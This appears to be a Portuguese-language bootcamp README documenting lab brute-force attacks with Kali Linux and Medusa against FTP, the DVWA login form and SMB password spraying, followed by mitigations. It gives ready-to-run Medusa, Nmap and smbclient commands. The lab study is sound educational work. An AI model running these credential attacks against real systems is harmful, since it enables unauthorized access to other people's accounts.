# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto do **Bootcamp Santander — Cibersegurança do Zero à Prática (DIO)**.

Este repositório documenta, em ambiente **controlado e autorizado**, a simulação de
ataques de **força bruta** contra serviços vulneráveis (FTP, formulário web e SMB),
usando o **Kali Linux** e a ferramenta **Medusa**, além das **medidas de mitigação**
para cada caso.

> ⚠️ **Aviso legal e ético**
> Todos os testes aqui descritos foram feitos em um **laboratório isolado**, com
> máquinas virtuais de minha propriedade (Kali Linux e Metasploitable 2 / DVWA) em
> **rede host-only**, sem acesso à internet. Ataques de força bruta contra sistemas
> de terceiros, sem autorização expressa por escrito, são **crime** (no Brasil, Lei
> 12.737/2012 — "Lei Carolina Dieckmann" — e Lei 14.155/2021). Use este material
> apenas para estudo e em ambientes que você controla.

---

## Sumário
1. [O que é força bruta](#1-o-que-é-força-bruta)
2. [Ambiente de laboratório](#2-ambiente-de-laboratório)
3. [Wordlists](#3-wordlists)
4. [Cenário 1 — Força bruta em FTP](#4-cenário-1--força-bruta-em-ftp)
5. [Cenário 2 — Força bruta em formulário web (DVWA)](#5-cenário-2--força-bruta-em-formulário-web-dvwa)
6. [Cenário 3 — Password spraying em SMB](#6-cenário-3--password-spraying-em-smb)
7. [Outras ferramentas](#7-outras-ferramentas)
8. [Medidas de mitigação](#8-medidas-de-mitigação)
9. [Conclusão](#9-conclusão)

---

## 1. O que é força bruta

Um ataque de **força bruta** tenta descobrir uma credencial testando muitas
combinações de usuário e senha até acertar. Variações comuns:

| Técnica | Como funciona |
|---|---|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres. Lento. |
| **Ataque de dicionário** | Testa senhas de uma lista (wordlist) de valores prováveis. |
| **Credential stuffing** | Reusa pares usuário/senha vazados em outros serviços. |
| **Password spraying** | Testa **poucas** senhas comuns contra **muitos** usuários, para não travar contas. |

A **Medusa** é um brute-forcer paralelo e modular: suporta FTP, SSH, HTTP, SMB,
MySQL, entre outros. Sintaxe geral:

```bash
medusa -h <alvo> -u <usuario> -P <wordlist_senhas> -M <modulo>
# -h host | -H arquivo de hosts
# -u usuário único | -U arquivo de usuários
# -p senha única   | -P arquivo de senhas
# -M módulo do serviço (ftp, http, smbnt, ssh...)
# -t nº de threads paralelas
```

## 2. Ambiente de laboratório

Duas máquinas virtuais no **VirtualBox**, em **rede interna / host-only** (sem
saída para a internet):

| VM | Papel | Observações |
|---|---|---|
| **Kali Linux** | Atacante | Já traz Medusa, Hydra, Nmap, smbclient. |
| **Metasploitable 2** | Alvo vulnerável | Login padrão `msfadmin` / `msfadmin`. Hospeda FTP, SMB e o DVWA. |

Passos de configuração resumidos (detalhe em `scripts/00-setup-lab.md`):

1. Importar as duas VMs no VirtualBox.
2. Em cada VM: *Configurações → Rede → Rede interna* (mesmo nome, ex.: `labnet`).
3. Subir as VMs, no Metasploitable rodar `ifconfig` para anotar o IP (ex.: `192.168.56.104`).
4. No Kali, confirmar conectividade: `ping -c2 192.168.56.104`.

> Nos exemplos abaixo o alvo é `192.168.56.104`. Troque pelo IP da sua VM.

## 3. Wordlists

Para o laboratório, duas listas pequenas bastam (arquivos em [`/wordlists`](./wordlists)):

- [`usuarios.txt`](./wordlists/usuarios.txt) — usuários comuns.
- [`senhas.txt`](./wordlists/senhas.txt) — senhas fracas comuns.

Em um teste real, usam-se listas maiores já incluídas no Kali, como
`/usr/share/wordlists/rockyou.txt` (descompactar com `gunzip`).

## 4. Cenário 1 — Força bruta em FTP

O Metasploitable expõe um servidor FTP (porta 21). Primeiro confirmamos o serviço:

```bash
nmap -p 21 -sV 192.168.56.104
```

Ataque com a Medusa usando as wordlists:

```bash
medusa -h 192.168.56.104 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```

Saída esperada (resumida): a Medusa marca `ACCOUNT FOUND` quando acerta, por
exemplo `msfadmin` / `msfadmin`. Registre o print em `/images`.

## 5. Cenário 2 — Força bruta em formulário web (DVWA)

O **DVWA** (Damn Vulnerable Web Application) roda no Metasploitable em
`http://192.168.56.104/dvwa` (login inicial `admin` / `password`).

Para atacar um formulário web é preciso conhecer os campos e a mensagem de erro.
Com a Medusa (módulo `web-form`):

```bash
medusa -h 192.168.56.104 -u admin -P wordlists/senhas.txt -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed"
```

> Observação: o ataque a formulário é sensível à versão do DVWA e ao nível de
> segurança configurado (DVWA Security = *low*). Em muitos casos o **Hydra** é mais
> prático para formulários — ver `scripts/02-dvwa-hydra.sh`.

## 6. Cenário 3 — Password spraying em SMB

Cenário "empresa mal configurada": vários usuários e uma senha comum.

1. **Enumerar usuários** com Nmap:
   ```bash
   nmap -p 445 --script smb-enum-users 192.168.56.104
   ```
   Salve os nomes encontrados em `wordlists/usuarios.txt`.

2. **Password spraying** com a Medusa (módulo `smbnt`), uma senha para todos:
   ```bash
   medusa -h 192.168.56.104 -U wordlists/usuarios.txt -p "Senha123" -M smbnt -t 2
   ```

3. **Validar o acesso** com o smbclient:
   ```bash
   smbclient -L //192.168.56.104 -U msfadmin
   ```

## 7. Outras ferramentas

Vistas no curso e úteis para comparação (exemplos em `/scripts`):

| Ferramenta | Uso principal |
|---|---|
| **Hydra** | Força bruta multiprotocolo; forte em formulários web. |
| **Ncrack** | Focada em serviços de rede (RDP, SSH). |
| **John the Ripper** | Quebra de **hashes** de senha offline. |
| **WPScan** | Enumeração e brute force em WordPress. |
| **Patator** | Multiuso, muito flexível. |

## 8. Medidas de mitigação

O objetivo final da segurança defensiva. Contra força bruta:

- **Bloqueio de conta / rate limiting**: travar ou atrasar após N tentativas falhas (ex.: `fail2ban`).
- **Senhas fortes** e proibição de senhas comuns/vazadas.
- **MFA (autenticação multifator)**: mesmo com a senha certa, o atacante não entra.
- **CAPTCHA** em formulários web após erros.
- **Desativar serviços e contas desnecessárias** (ex.: FTP anônimo, contas padrão).
- **Monitoramento e alertas** de picos de autenticação falha (SIEM).
- **Trocar credenciais padrão** (o `msfadmin`/`msfadmin` do alvo é o exemplo do que NÃO fazer).
- **Troca de portas e segmentação de rede** para reduzir a superfície.

## 9. Conclusão

Reproduzindo os ataques em laboratório fica claro por que **credenciais fracas e
padrão** são uma das maiores portas de entrada. O mesmo ferramental usado no ataque
(Medusa, Hydra, Nmap) serve ao time de defesa para **auditar a própria infraestrutura**
antes que um atacante o faça. A defesa prática combina **senhas fortes + MFA +
bloqueio de tentativas + monitoramento**.

---

*Projeto educacional. Ambiente isolado e autorizado. Autor: Bruno Victor da Silva — Bootcamp Santander Cibersegurança / DIO.*
